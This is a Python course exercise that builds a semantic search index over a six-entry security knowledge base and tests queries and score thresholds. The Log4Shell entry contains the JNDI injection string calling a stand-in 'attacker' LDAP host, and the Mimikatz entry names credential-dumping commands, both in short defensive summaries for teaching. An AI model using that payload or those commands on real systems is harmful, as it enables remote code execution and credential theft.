# Exercise 3 — Semantic Search over a Security Knowledge Base
#
# Builds a minimal semantic search engine from scratch:
# 1. Index: encode a document corpus into vectors (done once)
# 2. Query: encode the question, rank documents by cosine similarity
# This is the retrieval half of a RAG pipeline.
#
# pip install sentence-transformers

import numpy as np
from sentence_transformers import SentenceTransformer
from sklearn.metrics.pairwise import cosine_similarity

# ============================================================
#   TASK 1: Index the knowledge base
# ============================================================
print("=" * 60)
print("  TASK 1: Index the Knowledge Base")
print("=" * 60)

# Security knowledge base: 6 documents covering different topics.
# Only "text" is encoded; "title" and "id" come back with each result.
KB = [
    {
        "id": "log4shell",
        "title": "CVE-2021-44228 Log4Shell",
        "text": (
            "Critical RCE in Apache Log4j2. Attack vector: inject ${jndi:ldap://attacker/x} "
            "into any logged field. No authentication required. Remediation: upgrade to 2.17.1+. "
            "Detection: outbound LDAP from app servers, jndi patterns in HTTP headers and User-Agent."
        ),
    },
    {
        "id": "mimikatz",
        "title": "Mimikatz Credential Theft",
        "text": (
            "Extracts plaintext passwords and NTLM hashes from Windows LSASS memory. "
            "Techniques: sekurlsa::logonpasswords, lsadump::dcsync, Golden Ticket attacks. "
            "Detection: LSASS memory access by non-system processes (Sysmon Event 10). "
            "Mitigations: Credential Guard, disable WDigest, Protected Users group."
        ),
    },
    {
        "id": "ransomware_response",
        "title": "Ransomware Incident Response Playbook",
        "text": (
            "Phase 1 (0-30 min): Confirm indicators, identify Patient Zero, assess blast radius. "
            "Phase 2: Isolate via VLAN, do NOT shutdown. Disable accounts, block C2 at perimeter. "
            "Phase 3: Remove persistence, reset all credentials, patch initial access vector. "
            "Phase 4: Restore from clean backups, prioritise critical systems, monitor for re-infection."
        ),
    },
    {
        "id": "lateral_movement",
        "title": "Lateral Movement Detection",
        "text": (
            "Detect lateral movement with: SMB authentication anomalies (Event 4624 type 3), "
            "unusual RDP connections, PsExec or WMI remote execution, Pass-the-Hash indicators. "
            "Baseline normal admin behaviour first. Alert on admin tools appearing on non-admin hosts."
        ),
    },
    {
        "id": "phishing",
        "title": "Phishing Email Analysis",
        "text": (
            "Identify phishing by checking: SPF/DKIM/DMARC alignment, sender domain age, "
            "URL redirect chains, attachment hashes against VirusTotal. "
            "Spear-phishing uses OSINT from LinkedIn and social media to target specific individuals."
        ),
    },
    {
        "id": "network_segmentation",
        "title": "Network Segmentation for Defence",
        "text": (
            "Segment networks to limit blast radius: DMZ for internet-facing services, "
            "separate VLAN for OT/ICS systems, isolated network for domain controllers. "
            "Implement zero-trust: verify every request, assume breach mentality. "
            "Microsegmentation with host-based firewall rules prevents lateral movement."
        ),
    },
]

# Load the sentence embedding model
print("\nLoading all-MiniLM-L6-v2...")
model = SentenceTransformer("all-MiniLM-L6-v2")

# Encode all document text fields into vectors (Phase 1 — indexing)
# Each document's text becomes a searchable unit in the vector store
doc_texts = [doc["text"] for doc in KB]
doc_embeddings = model.encode(doc_texts)

print(f"\nIndexed {len(KB)} documents.")
print(f"Embedding matrix shape: {doc_embeddings.shape}")
for doc in KB:
    print(f"  - {doc['title']}")


# ============================================================
#   TASK 2: Implement the search function
# ============================================================
print("\n" + "=" * 60)
print("  TASK 2: Implement Search Function")
print("=" * 60)


def search(query, top_k=3, min_score=0.0):
    """Semantic search: encode the query, rank documents by cosine similarity.

    Args:
        query:     Natural language question
        top_k:     Number of results to return
        min_score: Minimum similarity score threshold (Task 4 bonus)

    Returns:
        List of (score, doc) tuples sorted by similarity descending
    """
    # Encode the query into the same vector space as the documents
    query_vec = model.encode([query])

    # Cosine similarity between the query and every document
    scores = cosine_similarity(query_vec, doc_embeddings)[0]

    # Pair each score with its document, sort by score descending
    results = []
    for idx in np.argsort(scores)[::-1][:top_k]:
        if scores[idx] >= min_score:
            results.append((float(scores[idx]), KB[idx]))

    return results


# Quick test
test_results = search("credential theft detection")
print(f"\nTest query: 'credential theft detection'")
print(f"Returned {len(test_results)} results.")
for score, doc in test_results:
    print(f"  {score:.4f} | {doc['title']}")


# ============================================================
#   TASK 3: Run 3 queries and evaluate
# ============================================================
print("\n" + "=" * 60)
print("  TASK 3: Run 3 Security Queries")
print("=" * 60)

queries = [
    "how do I detect mimikatz credential dumping?",
    "what should I do when ransomware hits?",
    "how to prevent attackers from moving between systems?",
]

for query in queries:
    results = search(query, top_k=3)
    print(f"\nQuery: {query}")
    for score, doc in results:
        print(f"  {score:.4f} | {doc['title']}")
    # Evaluation: check if the most relevant doc is at rank 1
    top_doc = results[0][1]["id"] if results else None
    print(f"  Top result: {top_doc}")

# The right document is first for all three queries, but the ransomware playbook
# wins by only 0.004. Its text never says "ransomware"; only its title does, and
# the title is not encoded. Encoding title and text together raises it to 0.6208.


# ============================================================
#   TASK 4 (Bonus): Threshold filtering
# ============================================================
print("\n" + "=" * 60)
print("  TASK 4 (Bonus): Threshold Filtering")
print("=" * 60)

# With min_score filtering, results with a low score are dropped.
# An out-of-scope query should return zero results, but a threshold that is
# too strict also hides documents that do answer the question.
threshold_queries = [
    "what is network segmentation?",
    "what should I do when ransomware hits?",
    "best pizza restaurants nearby",     # out-of-scope query
]
test_queries = [(query, threshold) for threshold in (0.4, 0.2) for query in threshold_queries]

for query, threshold in test_queries:
    results = search(query, top_k=6, min_score=threshold)
    print(f"\nQuery: '{query}' (threshold={threshold})")
    if results:
        for score, doc in results:
            print(f"  {score:.4f} | {doc['title']}")
    else:
        print("  No results above threshold.")

print("\nKey insight: 0.4 rejects the pizza question, but it also hides the right")
print("ransomware playbook. 0.2 keeps the playbook and still rejects the pizza.")
print("Pick the threshold by testing questions with known answers.")

print("\n--- Exercise 3 complete. Lesson 2 done! ---")
